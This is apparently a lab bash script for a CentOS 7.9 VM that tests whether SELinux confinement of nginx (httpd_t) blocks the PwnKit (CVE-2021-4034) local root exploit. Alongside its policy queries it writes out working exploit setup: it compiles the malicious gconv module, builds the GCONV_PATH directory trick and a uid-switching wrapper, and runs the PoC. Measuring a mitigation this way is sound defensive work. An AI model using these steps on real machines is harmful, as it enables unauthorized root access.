#!/bin/bash
# vm310_selinux_probe.sh — run INSIDE the CentOS 7.9 (kernel 3.10.0-1160) VM as root.
# PH10-VM310-03: does SELinux Enforcing (httpd_t, nginx.org RPM via systemd) block the
# PwnKit path from the nginx worker's domain?  Static policy queries + uid 997/httpd_t emulation.
echo "=== vm310_selinux_probe begin $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
echo "--- [0] context"
getenforce
rpm -q nginx polkit sudo selinux-policy
ps -eo user,pid,label,args | grep -E "nginx" | grep -v grep
ls -Z /usr/bin/pkexec /usr/bin/sudo /usr/lib/polkit-1/polkit-agent-helper-1
id nginx
ls -Z /tmp/pk | head -8

yum install -y setools-console > /tmp/yum_setools.log 2>&1; echo "setools_rc=$?"; rpm -q setools-console

echo "--- [S1] httpd_t execute bin_t"
sesearch -A -s httpd_t -t bin_t -c file -p execute | head -8
echo "--- [S2] httpd_t execute tmp types"
for t in tmp_t user_tmp_t httpd_tmp_t; do echo "## $t"; sesearch -A -s httpd_t -t $t -c file -p execute | head -6; done
echo "--- [S3] httpd_t file access to tmp types"
for t in tmp_t user_tmp_t httpd_tmp_t; do echo "## $t"; sesearch -A -s httpd_t -t $t -c file -p read,write,open,create,getattr | head -10; done
echo "--- [S4] transitions from httpd_t"
sesearch -T -s httpd_t | head -25
echo "--- [S5] httpd_t execute rules mentioning bin/sudo/polkit"
sesearch -A -s httpd_t -c file -p execute | grep -E "bin_t|sudo_exec_t|policykit|pkexec" | head -10
echo "--- [S6] httpd_t process transitions / setuid caps"
sesearch -A -s httpd_t -c process -p transition,dyntransition,setcurrent | head -8
sesearch -A -s httpd_t -c capability -p setuid,setgid,setcap,sys_ptrace | head -8

echo "--- [E0] control: PwnKit as labuser (unconfined_t), polkit $(rpm -q --qf '%{VERSION}-%{RELEASE}' polkit)"
rm -f /tmp/pwnkit_root.txt
runuser -u labuser -- sh -c 'cd /tmp/pk && ./cve-2021-4034' 2>&1 | head -5
echo "control_rc=$?"
if [ -e /tmp/pwnkit_root.txt ]; then echo "CONTROL_PROOF:"; head -1 /tmp/pwnkit_root.txt; else echo "CONTROL_NO_PROOF"; fi

echo "--- [E1] emulation: uid 997(nginx) inside httpd_t running the same PoC"
rm -rf /tmp/pk_httpd; mkdir -p /tmp/pk_httpd
cp /tmp/pk/gconv-modules /tmp/pk/cve-2021-4034 /tmp/pk_httpd/
sed 's#/tmp/pwnkit_root.txt#/tmp/pk_httpd/root_proof.txt#g' /root/pwnkit_proof.c > /tmp/pk_httpd/pwnkit_proof.c
gcc -Wall -shared -fPIC -o /tmp/pk_httpd/pwnkit.so /tmp/pk_httpd/pwnkit_proof.c 2>&1 && echo "so_build_ok"
mkdir -p "/tmp/pk_httpd/GCONV_PATH=."
cp /tmp/pk_httpd/pwnkit.so "/tmp/pk_httpd/GCONV_PATH=./pwnkit.so:."
cat > /tmp/pk_httpd/run_as_nginx.c <<'EOF'
#include <unistd.h>
#include <stdio.h>
int main(int argc, char **argv) {
    if (argc < 3) return 2;
    if (chdir(argv[1])) { perror("chdir"); return 112; }
    if (setgid(995)) { perror("setgid"); return 111; }
    if (setuid(997)) { perror("setuid"); return 111; }
    execv(argv[2], &argv[2]);
    perror("execv");
    return 113;
}
EOF
gcc -o /tmp/pk_httpd/run_as_nginx /tmp/pk_httpd/run_as_nginx.c 2>&1 && echo "wrapper_build_ok"
chcon -R -t httpd_tmp_t /tmp/pk_httpd 2>&1
ls -Z /tmp/pk_httpd | head -10
echo "## runcon -t httpd_t -- id:"
runcon -t httpd_t -- id 2>&1
rm -f /tmp/pk_httpd/root_proof.txt
echo "## exploit from uid 997 in httpd_t:"
runcon -t httpd_t -- /tmp/pk_httpd/run_as_nginx /tmp/pk_httpd /tmp/pk_httpd/cve-2021-4034 2>&1 | head -8
echo "httpd_exploit_rc=$?"
if [ -e /tmp/pk_httpd/root_proof.txt ]; then echo "HTTPD_PROOF:"; head -2 /tmp/pk_httpd/root_proof.txt; else echo "HTTPD_NO_PROOF"; fi

echo "--- [E2] recent AVC denials"
ausearch -m avc -ts recent 2>&1 | tail -30
echo "=== vm310_selinux_probe end ==="
